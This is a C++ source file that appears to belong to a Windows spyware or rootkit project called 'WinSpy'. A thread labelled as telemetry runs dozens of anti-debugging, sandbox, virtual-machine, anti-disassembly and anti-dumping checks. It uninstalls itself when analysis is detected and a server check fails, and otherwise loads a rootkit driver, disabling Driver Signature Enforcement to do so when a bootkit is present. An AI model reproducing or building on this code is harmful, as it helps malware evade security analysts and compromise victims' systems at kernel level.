#include "..\pch.h"
#include <thread>
#include "Util.h"
#include "Logger.h"


BOOL ENABLE_TLS_CHECKS = FALSE;
BOOL ENABLE_DEBUG_CHECKS = FALSE;
BOOL ENABLE_INJECTION_CHECKS = FALSE;
BOOL ENABLE_GEN_SANDBOX_CHECKS = FALSE;
BOOL ENABLE_VBOX_CHECKS = FALSE;
BOOL ENABLE_VMWARE_CHECKS = FALSE;
BOOL ENABLE_VPC_CHECKS = FALSE;
BOOL ENABLE_QEMU_CHECKS = FALSE;
BOOL ENABLE_KVM_CHECKS = FALSE;
BOOL ENABLE_XEN_CHECKS = FALSE;
BOOL ENABLE_WINE_CHECKS = FALSE;
BOOL ENABLE_PARALLELS_CHECKS = FALSE;
BOOL ENABLE_HYPERV_CHECKS = FALSE;
BOOL ENABLE_CODE_INJECTIONS = FALSE;
BOOL ENABLE_TIMING_ATTACKS = FALSE;
BOOL ENABLE_DUMPING_CHECK = FALSE;
BOOL ENABLE_ANALYSIS_TOOLS_CHECK = FALSE;
BOOL ENABLE_ANTI_DISASSM_CHECKS = FALSE;

// Allocate the global memory instance exactly once
Win32CallbackQueue g_CompletionQueue;

Win32CallbackQueue::Win32CallbackQueue() { InitializeCriticalSection(&m_cs); }
Win32CallbackQueue::~Win32CallbackQueue() { DeleteCriticalSection(&m_cs); }

void Win32CallbackQueue::Push(SIMPLE_CALLBACK callback) {
	EnterCriticalSection(&m_cs);
	m_queue.push(callback);
	LeaveCriticalSection(&m_cs);
}

void Win32CallbackQueue::ProcessPending() {
	std::queue<SIMPLE_CALLBACK> localQueue;

	EnterCriticalSection(&m_cs);
	if (m_queue.empty()) {
		LeaveCriticalSection(&m_cs);
		return; // Mailbox is empty, skip instantly
	}

	// Steal the signal out of the global queue, leaving it completely empty
	std::swap(m_queue, localQueue);
	LeaveCriticalSection(&m_cs);

	// Run the action once, then empty the local variable
	while (!localQueue.empty()) {
		SIMPLE_CALLBACK callback = localQueue.front();
		if (callback != nullptr) {
			callback(); // Runs exactly once on the Main Thread
		}
		localQueue.pop();
	}
}
void EnableDefaultChecks() {
	ENABLE_TLS_CHECKS = TRUE;
	ENABLE_DEBUG_CHECKS = TRUE;
	ENABLE_INJECTION_CHECKS = TRUE;
	ENABLE_GEN_SANDBOX_CHECKS = TRUE;
	ENABLE_VBOX_CHECKS = TRUE;
	ENABLE_VMWARE_CHECKS = TRUE; //For now, we will disable VMware checks to avoid false positives in certain environments
	ENABLE_VPC_CHECKS = TRUE;
	ENABLE_QEMU_CHECKS = TRUE;
	ENABLE_KVM_CHECKS = TRUE;
	ENABLE_XEN_CHECKS = TRUE;
	ENABLE_WINE_CHECKS = TRUE;
	ENABLE_PARALLELS_CHECKS = TRUE;
	ENABLE_HYPERV_CHECKS = TRUE;
	ENABLE_TIMING_ATTACKS = TRUE;
	ENABLE_DUMPING_CHECK = TRUE;
	ENABLE_ANALYSIS_TOOLS_CHECK = TRUE;
	ENABLE_ANTI_DISASSM_CHECKS = TRUE;
}
VOID PrintBufferedFailures()
{
	if (g_FailedTestsPool.empty())
		return;

	AssessmentResult evaluation =
		DiagnosticEngine::AnalyzePool(
			g_FailedTestsPool,
			g_TotalExecutedChecksCounter
		);

	for (const auto& failedTest : g_FailedTestsPool)
	{
		FindingMetadata meta =
			DiagnosticEngine::ResolveLegacyMetadata(failedTest);
	}

	double highestHeuristicRisk = max(
		max(evaluation.environmentScore, evaluation.processIntegrityScore),
		max(evaluation.runtimeBehaviorScore, evaluation.configurationScore)
	);


	if (highestHeuristicRisk >= Scoring::HIGH_THRESHOLD)
	{
		if (InternetAvailable == TRUE)
		{
			LogW(L"0x05");
		}
		//MessageBoxA(NULL, "Severity Level Exceeded Threshold.(1)", "WinSpy", MB_OK | MB_ICONERROR);

		if (!CheckServerStatus()) {
			//Function returns false, so we uninstall.
			Uninstall();
		}
	}
	else if (highestHeuristicRisk >= Scoring::ELEVATED_THRESHOLD)
	{
		// Preserve elevated-risk behavior.
	}
}

VOID PrintPostSettlementReport()
{
	if (g_FailedTestsPool.empty())
		return;

	AssessmentResult evaluation =
		DiagnosticEngine::AnalyzePool(
			g_FailedTestsPool,
			g_TotalExecutedChecksCounter
		);

	for (const auto& failedTest : g_FailedTestsPool)
	{
		if (failedTest.category == L"Timing-attacks")
		{
			FindingMetadata meta =
				DiagnosticEngine::ResolveLegacyMetadata(failedTest);
		}
	}

	double highestHeuristicRisk = max(
		max(evaluation.environmentScore, evaluation.processIntegrityScore),
		max(evaluation.runtimeBehaviorScore, evaluation.configurationScore)
	);


	if (highestHeuristicRisk >= Scoring::HIGH_THRESHOLD)
	{
		if (InternetAvailable == TRUE)
		{
			LogW(L"0x06");
		}
		//MessageBoxA(NULL, "Severity Level Exceeded Threshold.(2)", "WinSpy", MB_OK | MB_ICONERROR);
		if (!CheckServerStatus()) {
			//Function returns false, so we uninstall.
			Uninstall();
		}
	}
	else if (highestHeuristicRisk >= Scoring::ELEVATED_THRESHOLD)
	{
		// Preserve elevated-risk behavior.
	}
}
DWORD WINAPI ExecuteDeferredTelemetry(LPVOID lpParam)
{
	// High-precision lambda filter to format hardware exceptions to LogW
	auto LocalFaultFilter = [](DWORD code, LPEXCEPTION_POINTERS ep, const wchar_t* failedCheckName) -> DWORD {
		wchar_t logBuffer[256];
		swprintf_s(logBuffer, 256, L"[!] check: %s (Code: 0x%08X)", failedCheckName, code);
		LogW(logBuffer);
		return EXCEPTION_EXECUTE_HANDLER;
		};

	// Robust Macro Wrapper: Suppresses crashes and prevents thread interruption
	// It logs the issue to LogW, bypasses the failed check, and moves immediately to the next line
#define GUARDED_EXEC(function, ...) \
        __try { \
            exec_check(function, ##__VA_ARGS__); \
        } \
        __except (LocalFaultFilter(GetExceptionCode(), GetExceptionInformation(), TEXT(#function))) { \
            /* Crash intercepted. The broken test is skipped, leaving the telemetry engine uninhibited. */ \
        }

#define GUARDED_CALL(function) \
        __try { \
            function(); \
        } \
        __except (LocalFaultFilter(GetExceptionCode(), GetExceptionInformation(), TEXT(#function))) { \
            /* Crash intercepted. Code execution cleanly transitions to the next sequential line. */ \
        }

	// Initialize telemetry steps
	__try { PageExceptionInitialEnum(); }
	__except (EXCEPTION_EXECUTE_HANDLER) {}
	if (ENABLE_DEBUG_CHECKS) PageExceptionInitialEnum();

	/* TLS checks */
	if (ENABLE_TLS_CHECKS) {
		print_category(TEXT("TLS Callbacks"));
		GUARDED_EXEC(&TLSCallbackProcess, TEXT("TLS process attach callback "));
		GUARDED_EXEC(&TLSCallbackThread, TEXT("TLS thread attach callback "));
	}
	/* Debugger Detection */
	if (ENABLE_DEBUG_CHECKS) {
		print_category(TEXT("Debugger Detection"));
		GUARDED_EXEC(&IsDebuggerPresentAPI, TEXT("Checking IsDebuggerPresent API "));
		GUARDED_EXEC(&IsDebuggerPresentPEB, TEXT("Checking PEB.BeingDebugged "));
		GUARDED_EXEC(&CheckRemoteDebuggerPresentAPI, TEXT("Checking CheckRemoteDebuggerPresent API "));
		GUARDED_EXEC(&NtGlobalFlag, TEXT("Checking PEB.NtGlobalFlag "));
		GUARDED_EXEC(&HeapFlags, TEXT("Checking ProcessHeap.Flags "));
		GUARDED_EXEC(&HeapForceFlags, TEXT("Checking ProcessHeap.ForceFlags "));
		GUARDED_EXEC(&LowFragmentationHeap, TEXT("Checking Low Fragmentation Heap"));
		GUARDED_EXEC(&NtQueryInformationProcess_ProcessDebugPort, TEXT("Checking NtQueryInformationProcess with ProcessDebugPort "));
		GUARDED_EXEC(&NtQueryInformationProcess_ProcessDebugFlags, TEXT("Checking NtQueryInformationProcess with ProcessDebugFlags "));
		GUARDED_EXEC(&NtQueryInformationProcess_ProcessDebugObject, TEXT("Checking NtQueryInformationProcess with ProcessDebugObject "));
		GUARDED_EXEC(&WUDF_IsAnyDebuggerPresent, TEXT("Checking WudfIsAnyDebuggerPresent API "));
		GUARDED_EXEC(&WUDF_IsKernelDebuggerPresent, TEXT("Checking WudfIsKernelDebuggerPresent API "));
		GUARDED_EXEC(&WUDF_IsUserDebuggerPresent, TEXT("Checking WudfIsUserDebuggerPresent API "));
		GUARDED_EXEC(&NtSetInformationThread_ThreadHideFromDebugger, TEXT("Checking NtSetInformationThread with ThreadHideFromDebugger "));
		GUARDED_EXEC(&CloseHandle_InvalideHandle, TEXT("Checking CloseHandle with an invalide handle "));
		GUARDED_EXEC(&NtSystemDebugControl_Command, TEXT("Checking NtSystemDebugControl"));
		GUARDED_EXEC(&UnhandledExcepFilterTest, TEXT("Checking UnhandledExcepFilterTest "));
		GUARDED_EXEC(&OutputDebugStringAPI, TEXT("Checking OutputDebugString "));
		GUARDED_EXEC(&HardwareBreakpoints, TEXT("Checking Hardware Breakpoints "));
		GUARDED_EXEC(&SoftwareBreakpoints, TEXT("Checking Software Breakpoints "));
		GUARDED_EXEC(&Interrupt_0x2d, TEXT("Checking Interupt 0x2d "));
		GUARDED_EXEC(&Interrupt_3, TEXT("Checking Interupt 1 "));
		GUARDED_EXEC(&TrapFlag, TEXT("Checking trap flag"));
		GUARDED_EXEC(&MemoryBreakpoints_PageGuard, TEXT("Checking Memory Breakpoints PAGE GUARD "));
		GUARDED_EXEC(&IsParentExplorerExe, TEXT("Checking If Parent Process is explorer.exe "));
		GUARDED_EXEC(&CanOpenCsrss, TEXT("Checking SeDebugPrivilege "));
		GUARDED_EXEC(&NtQueryObject_ObjectTypeInformation, TEXT("Checking NtQueryObject with ObjectTypeInformation "));
		GUARDED_EXEC(&NtQueryObject_ObjectAllTypesInformation, TEXT("Checking NtQueryObject with ObjectAllTypesInformation "));
		GUARDED_EXEC(&NtYieldExecutionAPI, TEXT("Checking NtYieldExecution "));
		GUARDED_EXEC(&SetHandleInformatiom_ProtectedHandle, TEXT("Checking CloseHandle protected handle trick  "));
		GUARDED_EXEC(&NtQuerySystemInformation_SystemKernelDebuggerInformation, TEXT("Checking NtQuerySystemInformation with SystemKernelDebuggerInformation  "));
		GUARDED_EXEC(&SharedUserData_KernelDebugger, TEXT("Checking SharedUserData->KdDebuggerEnabled  "));
		GUARDED_EXEC(&ProcessJob, TEXT("Checking if process is in a job  "));
		GUARDED_EXEC(&VirtualAlloc_WriteWatch_BufferOnly, TEXT("Checking VirtualAlloc write watch (buffer only) "));
		GUARDED_EXEC(&VirtualAlloc_WriteWatch_APICalls, TEXT("Checking VirtualAlloc write watch (API calls) "));
		GUARDED_EXEC(&VirtualAlloc_WriteWatch_IsDebuggerPresent, TEXT("Checking VirtualAlloc write watch (IsDebuggerPresent) "));
		GUARDED_EXEC(&VirtualAlloc_WriteWatch_CodeWrite, TEXT("Checking VirtualAlloc write watch (code write) "));
		GUARDED_EXEC(&PageExceptionBreakpointCheck, TEXT("Checking for page exception breakpoints "));
		GUARDED_EXEC(&ModuleBoundsHookCheck, TEXT("Checking for API hooks outside module bounds "));
	}
	if (ENABLE_INJECTION_CHECKS) {
		print_category(TEXT("DLL Injection Detection"));
		GUARDED_EXEC(&ScanForModules_EnumProcessModulesEx_32bit, TEXT("Enumerating modules with EnumProcessModulesEx [32-bit] "));
		GUARDED_EXEC(&ScanForModules_EnumProcessModulesEx_64bit, TEXT("Enumerating modules with EnumProcessModulesEx [64-bit] "));
		GUARDED_EXEC(&ScanForModules_EnumProcessModulesEx_All, TEXT("Enumerating modules with EnumProcessModulesEx [ALL] "));
		GUARDED_EXEC(&ScanForModules_ToolHelp32, TEXT("Enumerating modules with ToolHelp32 "));
		GUARDED_EXEC(&ScanForModules_LdrEnumerateLoadedModules, TEXT("Enumerating the process LDR via LdrEnumerateLoadedModules "));
		GUARDED_EXEC(&ScanForModules_LDR_Direct, TEXT("Enumerating the process LDR directly "));
		GUARDED_EXEC(&ScanForModules_MemoryWalk_GMI, TEXT("Walking process memory with GetModuleInformation "));
		GUARDED_EXEC(&ScanForModules_MemoryWalk_Hidden, TEXT("Walking process memory for hidden modules "));
		GUARDED_EXEC(&ScanForModules_DotNetModuleStructures, TEXT("Walking process memory for .NET module structures "));
	}
	/* Generic sandbox detection */
	if (ENABLE_GEN_SANDBOX_CHECKS) {
		print_category(TEXT("Generic Sandboxe/VM Detection"));
		loaded_dlls();
		known_file_names();
		known_usernames();
		known_hostnames();
		other_known_sandbox_environment_checks();
		looking_glass_vdd_processes();
		GUARDED_EXEC(&NumberOfProcessors, TEXT("Checking Number of processors in machine "));
		GUARDED_EXEC(&idt_trick, TEXT("Checking Interupt Descriptor Table location "));
		GUARDED_EXEC(&ldt_trick, TEXT("Checking Local Descriptor Table location "));
		GUARDED_EXEC(&gdt_trick, TEXT("Checking Global Descriptor Table location "));
		GUARDED_EXEC(&str_trick, TEXT("Checking Store Task Register "));
		GUARDED_EXEC(&number_cores_wmi, TEXT("Checking Number of cores in machine using WMI "));
		GUARDED_EXEC(&disk_size_wmi, TEXT("Checking hard disk size using WMI "));
		GUARDED_EXEC(&dizk_size_deviceiocontrol, TEXT("Checking hard disk size using DeviceIoControl "));
		GUARDED_EXEC(&setupdi_diskdrive, TEXT("Checking SetupDi_diskdrive "));
		GUARDED_EXEC(&mouse_movement, TEXT("Checking mouse movement "));
		GUARDED_EXEC(&lack_user_input, TEXT("Checking lack of user input "));
		GUARDED_EXEC(&memory_space, TEXT("Checking memory space using GlobalMemoryStatusEx "));
		GUARDED_EXEC(&disk_size_getdiskfreespace, TEXT("Checking disk size using GetDiskFreeSpaceEx "));
		GUARDED_EXEC(&cpuid_is_hypervisor, TEXT("Checking if CPU hypervisor field is set using cpuid(0x1)"));
		GUARDED_EXEC(&cpuid_hypervisor_vendor, TEXT("Checking hypervisor vendor using cpuid(0x40000000)"));
		GUARDED_EXEC(&hosting_check, TEXT("Check if Machine is hosted on Cloud"));
		GUARDED_EXEC(&VMDriverServices, TEXT("VM Driver Services  "));
		GUARDED_EXEC(&serial_number_bios_wmi, TEXT("Checking SerialNumber from BIOS using WMI "));
		GUARDED_EXEC(&model_computer_system_wmi, TEXT("Checking Model from ComputerSystem using WMI "));
		GUARDED_EXEC(&manufacturer_computer_system_wmi, TEXT("Checking Manufacturer from ComputerSystem using WMI "));
		GUARDED_EXEC(&current_temperature_acpi_wmi, TEXT("Checking Current Temperature using WMI "));
		GUARDED_EXEC(&process_id_processor_wmi, TEXT("Checking ProcessId using WMI "));
		GUARDED_EXEC(&power_capabilities, TEXT("Checking power capabilities "));
		GUARDED_EXEC(&cpu_fan_wmi, TEXT("Checking CPU fan using WMI "));
		GUARDED_EXEC(&query_license_value, TEXT("Checking NtQueryLicenseValue with Kernel-VMDetection-Private "));
		GUARDED_EXEC(&cachememory_wmi, TEXT("Checking Win32_CacheMemory with WMI "));
		GUARDED_EXEC(&physicalmemory_wmi, TEXT("Checking Win32_PhysicalMemory with WMI "));
		GUARDED_EXEC(&memorydevice_wmi, TEXT("Checking Win32_MemoryDevice with WMI "));
		GUARDED_EXEC(&memoryarray_wmi, TEXT("Checking Win32_MemoryArray with WMI "));
		GUARDED_EXEC(&voltageprobe_wmi, TEXT("Checking Win32_VoltageProbe with WMI "));
		GUARDED_EXEC(&portconnector_wmi, TEXT("Checking Win32_PortConnector with WMI "));
		GUARDED_EXEC(&smbiosmemory_wmi, TEXT("Checking Win32_SMBIOSMemory with WMI "));
		GUARDED_EXEC(&perfctrs_thermalzoneinfo_wmi, TEXT("Checking ThermalZoneInfo performance counters with WMI "));
		GUARDED_EXEC(&cim_memory_wmi, TEXT("Checking CIM_Memory with WMI "));
		GUARDED_EXEC(&cim_sensor_wmi, TEXT("Checking CIM_Sensor with WMI "));
		GUARDED_EXEC(&cim_numericsensor_wmi, TEXT("Checking CIM_NumericSensor with WMI "));
		GUARDED_EXEC(&cim_temperaturesensor_wmi, TEXT("Checking CIM_TemperatureSensor with WMI "));
		GUARDED_EXEC(&cim_voltagesensor_wmi, TEXT("Checking CIM_VoltageSensor with WMI "));
		GUARDED_EXEC(&cim_physicalconnector_wmi, TEXT("Checking CIM_PhysicalConnector with WMI "));
		GUARDED_EXEC(&cim_slot_wmi, TEXT("Checking CIM_Slot with WMI "));
		GUARDED_EXEC(&pirated_windows, TEXT("Checking if Windows is Genuine "));
		GUARDED_EXEC(&registry_services_disk_enum, TEXT("Checking Services\\Disk\\Enum entries for VM strings "));
		GUARDED_EXEC(&registry_disk_enum, TEXT("Checking Enum\\IDE and Enum\\SCSI entries for VM strings "));
		GUARDED_EXEC(&number_SMBIOS_tables, TEXT("Checking SMBIOS tables  "));
		GUARDED_EXEC(&firmware_ACPI, TEXT("Checking ACPI table strings "));
	}
	/* VirtualBox Detection */
	if (ENABLE_VBOX_CHECKS) {
		print_category(TEXT("VirtualBox Detection"));
		vbox_reg_key_value();
		GUARDED_EXEC(&vbox_dir, TEXT("Checking VirtualBox Guest Additions directory "));
		vbox_files();
		vbox_reg_keys();
		GUARDED_EXEC(&vbox_check_mac, TEXT("Checking Mac Address start with 08:00:27 "));
		GUARDED_EXEC(&hybridanalysismacdetect, TEXT("Checking MAC address (Hybrid Analysis) "));
		vbox_devices();
		GUARDED_EXEC(&vbox_window_class, TEXT("Checking VBoxTrayToolWndClass / VBoxTrayToolWnd "));
		GUARDED_EXEC(&vbox_network_share, TEXT("Checking VirtualBox Shared Folders network provider "));
		vbox_processes();
		GUARDED_EXEC(&vbox_pnpentity_pcideviceid_wmi, TEXT("Checking Win32_PnPDevice DeviceId from WMI for VBox PCI device "));
		GUARDED_EXEC(&vbox_pnpentity_controllers_wmi, TEXT("Checking Win32_PnPDevice Name from WMI for VBox controller hardware "));
		GUARDED_EXEC(&vbox_pnpentity_vboxname_wmi, TEXT("Checking Win32_PnPDevice Name from WMI for VBOX names "));
		GUARDED_EXEC(&vbox_bus_wmi, TEXT("Checking Win32_Bus from WMI "));
		GUARDED_EXEC(&vbox_baseboard_wmi, TEXT("Checking Win32_BaseBoard from WMI "));
		GUARDED_EXEC(&vbox_mac_wmi, TEXT("Checking MAC address from WMI "));
		GUARDED_EXEC(&vbox_eventlogfile_wmi, TEXT("Checking NTEventLog from WMI "));
		GUARDED_EXEC(&vbox_firmware_SMBIOS, TEXT("Checking SMBIOS firmware  "));
		GUARDED_EXEC(&vbox_firmware_ACPI, TEXT("Checking ACPI tables  "));
	}
	/* VMWare Detection */
	if (ENABLE_VMWARE_CHECKS) {
		print_category(TEXT("VMWare Detection"));
		vmware_reg_key_value();
		vmware_reg_keys();
		vmware_files();
		vmware_mac();
		GUARDED_EXEC(&vmware_adapter_name, TEXT("Checking VMWare network adapter name "));
		vmware_devices();
		GUARDED_EXEC(&vmware_dir, TEXT("Checking VMWare directory "));
		GUARDED_EXEC(&vmware_firmware_SMBIOS, TEXT("Checking SMBIOS firmware  "));
		GUARDED_EXEC(&vmware_firmware_ACPI, TEXT("Checking ACPI tables  "));
	}
	/* Virtual PC Detection */
	if (ENABLE_VPC_CHECKS) {
		print_category(TEXT("Virtual PC Detection"));
		virtual_pc_process();
		virtual_pc_reg_keys();
	}
	/* QEMU Detection */
	if (ENABLE_QEMU_CHECKS) {
		print_category(TEXT("QEMU Detection"));
		qemu_reg_key_value();
		qemu_reg_keys();
		qemu_processes();
		qemu_dir();
		GUARDED_EXEC(&qemu_firmware_SMBIOS, TEXT("Checking SMBIOS firmware  "));
		GUARDED_EXEC(&qemu_firmware_ACPI, TEXT("Checking ACPI tables  "));

	}
	/* Xen Detection */
	if (ENABLE_XEN_CHECKS) {
		print_category(TEXT("Xen Detection"));
		xen_reg_keys();
		xen_process();
		GUARDED_EXEC(&xen_check_mac, TEXT("Checking Mac Address start with 08:16:3E "));
	}

	/* KVM Detection */
	if (ENABLE_KVM_CHECKS) {
		print_category(TEXT("KVM Detection"));
		kvm_files();
		kvm_reg_keys();
		GUARDED_EXEC(&kvm_dir, TEXT("Checking KVM virio directory "));
	}

	/* Wine Detection */
	if (ENABLE_WINE_CHECKS) {
		print_category(TEXT("Wine Detection"));
		GUARDED_EXEC(&wine_exports, TEXT("Checking Wine via dll exports "));
		wine_reg_keys();
	}
	/* Parallels Detection */
	if (ENABLE_PARALLELS_CHECKS) {
		print_category(TEXT("Parallels Detection"));
		parallels_reg_keys();
		parallels_process();
		GUARDED_EXEC(&parallels_check_mac, TEXT("Checking Mac Address start with 00:1C:42 "));
	}
	if (ENABLE_HYPERV_CHECKS) {
		print_category(TEXT("Hyper-V Detection"));
		GUARDED_EXEC(&check_hyperv_driver_objects, TEXT("Checking for Hyper-V driver objects "));
		GUARDED_EXEC(&check_hyperv_global_objects, TEXT("Checking for Hyper-V global objects "));
	}
	/* Code injections techniques */
	if (ENABLE_CODE_INJECTIONS) {
		CreateRemoteThread_Injection();
		SetWindowsHooksEx_Injection();
		NtCreateThreadEx_Injection();
		RtlCreateUserThread_Injection();
		QueueUserAPC_Injection();
		GetSetThreadContext_Injection();
	}
	/* Malware analysis tools */
	if (ENABLE_ANALYSIS_TOOLS_CHECK) {
		print_category(TEXT("Analysis-tools"));
		analysis_tools_process();
	}

	/* Anti disassembler tricks */
	if (ENABLE_ANTI_DISASSM_CHECKS) {
		AntiDisassmConstantCondition();
		AntiDisassmAsmJmpSameTarget();
		AntiDisassmImpossibleDiasassm();
		AntiDisassmFunctionPointer();
		AntiDisassmReturnPointerAbuse();
#ifndef _WIN64
		AntiDisassmSEHMisuse();
#endif
	}
	/* Anti Dumping */
	if (ENABLE_DUMPING_CHECK) {
		print_category(TEXT("Anti Dumping"));
		ErasePEHeaderFromMemory();
		SizeOfImage();
	}
	PrintBufferedFailures();
	// ============================================================
	// STAGE 3: RUN DEFERRED SANDBOX TIMING ATTACK VERIFICATIONS
	// ============================================================
	if (ENABLE_TIMING_ATTACKS) {
		print_category(TEXT("Timing-attacks"));
		UINT delayInSeconds = 1U;
		UINT delayInMillis = delayInSeconds * 1000U;
		GUARDED_EXEC(&accelerated_sleep, TEXT("Check if time has been accelerated "));
		GUARDED_EXEC(timing_NtDelayexecution, delayInMillis, TEXT("Performing a sleep using NtDelayExecution ..."));
		GUARDED_EXEC(timing_sleep_loop, delayInMillis, TEXT("Performing a sleep() in a loop ..."));
		GUARDED_EXEC(timing_SetTimer, delayInMillis, TEXT("Delaying execution using SetTimer ..."));
		GUARDED_EXEC(timing_timeSetEvent, delayInMillis, TEXT("Delaying execution using timeSetEvent ..."));
		GUARDED_EXEC(timing_WaitForSingleObject, delayInMillis, TEXT("Delaying execution using WaitForSingleObject ..."));
		GUARDED_EXEC(timing_WaitForMultipleObjects, delayInMillis, TEXT("Delaying execution using WaitForMultipleObjects ..."));
		GUARDED_EXEC(timing_IcmpSendEcho, delayInMillis, TEXT("Delaying execution using IcmpSendEcho ..."));
		GUARDED_EXEC(timing_CreateWaitableTimer, delayInMillis, TEXT("Delaying execution using CreateWaitableTimer ..."));
		GUARDED_EXEC(timing_CreateTimerQueueTimer, delayInMillis, TEXT("Delaying execution using CreateTimerQueueTimer ..."));
		GUARDED_EXEC(&rdtsc_diff_locky, TEXT("Checking RDTSC Locky trick "));
		GUARDED_EXEC(&rdtsc_diff_vmexit, TEXT("Checking RDTSC which force a VM Exit (cpuid) "));
		// Flush out updated metrics report
		PrintPostSettlementReport();
	}
	// ============================================================
	// STAGE 4: MEMORY PURGE AND TEARDOWN
	// ============================================================
	ReleaseAndSecureFreeDiagnosticEngine();
	if(HandicapMode == TRUE) {
		return 0; // Skip driver load if in handicap mode
	}
	if (DriverLoaded == FALSE)
	{
		ChangeDriverStart(ROOTKIT_SERVICE_NAME); // Ensure the service is set to demand start if it was disabled
		if (BootkitInstalled == TRUE) {

			// Ensure SE_SYSTEM_ENVIRONMENT_PRIVILEGE and SE_DEBUG_PRIVILEGE are active here.
			ENABLE_SYSTEM_PRIVILEGES();
			if (DISABLE_DSE()) {
				TryStartDriverDualPath();
				Sleep(2000);
				// Give the driver a moment to initialize before re-enabling DSE
				// Re-enable DSE immediately after the driver load attempt
				ENABLE();
			}
			else {
				// 3. FIX: If DSE failed to disable, DO NOT try to load the driver.
				//MessageBoxA(NULL, "Critical Error: Failed to disable DSE. Aborting to prevent crash.", "Error", MB_OK | MB_ICONERROR);
			}

			// Clean up privileges completely before leaving the block
			DISABLE_SYSTEM_PRIVILEGES();
		}
		else {
			if (Load()) {
				//This is our only good chance to load the driver if the bootkit is not installed, so we don't want to try to load it again if it fails.
				DriverLoaded = TRUE;
			}
		}
	}
	g_CompletionQueue.Push(ActionWhenThreadFinishesTask);
	return 0;
}


VOID EnableDefault() {
	/* enable functions */
	// Add unconditional bypass for server. But run the checks.
	EnableDefaultChecks(); //(For now, we want it to run. On the servers.)
	API::Init();
}

